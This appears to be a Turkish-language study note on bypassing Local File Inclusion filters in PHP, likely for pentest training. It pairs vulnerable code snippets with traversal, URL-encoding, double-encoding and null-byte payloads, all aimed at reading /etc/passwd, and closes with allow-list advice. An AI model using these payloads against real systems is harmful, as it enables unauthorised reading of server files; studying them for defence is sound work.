# LFI: Bypass Yöntemleri

Koruma mekanizmaları genellikle yetersizdir; aşağıdaki tekniklerle aşılabilir.

## 1. Dizin Geçişi Filtreleri (Path Traversal Filters)

```php
$language = str_replace('../', '', $_GET['language']);
```

**Sorun:** Girdi yalnızca **bir kez** işlenir, çıktıya tekrar filtre uygulanmaz.

**Bypass:** `....//`
```
Payload:   ....//....//....//....//etc/passwd
Filtreden sonra: ../../../../etc/passwd
```
`../` kaldırılınca geriye yine `../` kalır. `..././` gibi varyasyonlar da aynı mantıkla çalışır.

## 2. Kodlama (URL Encoding)

`.` ve `/` karakterleri engelleniyorsa, `../` → `%2e%2e%2f` olarak kodlanır.

```
?language=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%65%74%63%2f%70%61%73%73%77%64
```

**Ne zaman işe yarar?** Filtre, istek **çözülmeden önce** ham URL üzerinde çalışıyorsa (ör. WAF/sunucu kuralı) — filtre `../`'i görmez, değer sonradan çözülür.

**Ne zaman işe yaramaz?** PHP, `$_GET` değerlerini uygulama koduna ulaşmadan **önce** zaten bir kez çözer. Dolayısıyla uygulama kodundaki bir filtre (ör. yukarıdaki `str_replace`) tek URL kodlamasıyla aşılamaz — çünkü filtreye ulaştığında değer zaten `../`'e dönmüştür.

## 3. İzin Verilen Yollar (Approved Paths)

```php
if (preg_match('/^\.\/languages\/.+$/', $_GET['language'])) {
    include($_GET['language']);
} else {
    echo 'Invalid path specified!';
}
```

**Bypass:** İzin verilen önekle başla, sonra `../` ile kök dizine çık:
```
?language=./languages/../../../../etc/passwd
```
Regex yalnızca **başlangıcı** kontrol ettiği için devamındaki `../` dizisi engellenmiyor.

## 4. Null Byte Enjeksiyonu

```php
include($_GET['language'] . '.php');
```

**Bypass (yalnızca PHP < 5.3.4):**
```
?language=/etc/passwd%00
```
`%00` dizeyi sonlandırır, `.php` eklenmeden önce kesilir.

**Önemli:** PHP 5.3.4 ve sonrasında null byte içeren yollar reddedilir — güncel sürümlerde çalışmaz.

## 5. Çift Kodlama (Double Encoding)

Tek kodlama yetmediğinde, girdi **iki kez** URL-encode edilir.

```
?language=%252e%252e%252f...
```

**Mantık:**
1. `%25` → `%` karakterinin kodlanmış hali.
2. İlk çözme: `%252e` → `%2e` (filtre hâlâ `../` görmez).
3. Uygulama değeri **ikinci kez** çözüyorsa (ör. `urldecode()` çağrısıyla) → `../` ortaya çıkar.

## Özet Tablo

| Koruma | Bypass Fikri |
|---|---|
| `../` filtresi (tek geçiş) | İç içe yazım: `....//` |
| Karakter filtresi | URL encoding: `%2e%2e%2f` |
| Önek kontrolü (regex) | Önekten sonra `../` ekle |
| `.php` uzantı eki | Null byte: `%00` (eski PHP) |
| Encode-farkında filtre | Çift encoding: `%252e` |

## Ek notlar (kaynak metinde yok)
- Null byte bypass'ı artık güncel sistemlerde çalışmaz; PentestTryHackMe gibi platformlarda görülse de gerçek dünyada (PHP ≥ 5.3.4) geçerliliği yok — bunu bir "tarihsel" teknik olarak hatırlamak önemli.
- Genel prensip: tüm bu bypass'lar, filtrenin **tek seferlik ve sıralı** çalışmasından kaynaklanıyor. Güvenilir çözüm, filtreleme yerine **izin listesi (whitelist)** ile dosya adının doğrudan kontrol edilmesidir (ör. sabit bir dizi içinden seçim yaptırmak).
